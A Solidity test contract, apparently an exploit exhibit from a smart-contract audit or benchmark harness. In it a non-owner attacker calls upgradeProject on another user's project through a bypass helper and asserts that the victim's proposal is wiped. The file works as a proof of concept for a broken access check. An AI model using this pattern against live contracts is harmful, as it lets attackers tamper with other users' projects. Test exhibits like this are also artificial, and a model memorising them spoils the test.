// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_270_L08_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xA77);
    bytes32 private constant PID = keccak256("victim-project");

    function _createProject(address user, bytes32 id) private {
        vm.prank(user);
        blueprint.createProjectIDAndProposalRequest(id, "base64RecParam", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _createProject(VICTIM, PID);

        (, bytes32 beforeProposal, ) = blueprint.getProjectInfo(PID);
        assertTrue(beforeProposal != bytes32(0), "victim project has no proposal");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", PID);
        vm.prank(ATTACKER);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "non-owner upgradeProject bypass failed");

        (, bytes32 afterProposal, ) = blueprint.getProjectInfo(PID);
        assertEq(afterProposal, bytes32(0), "project proposal was not reset");
    }
}
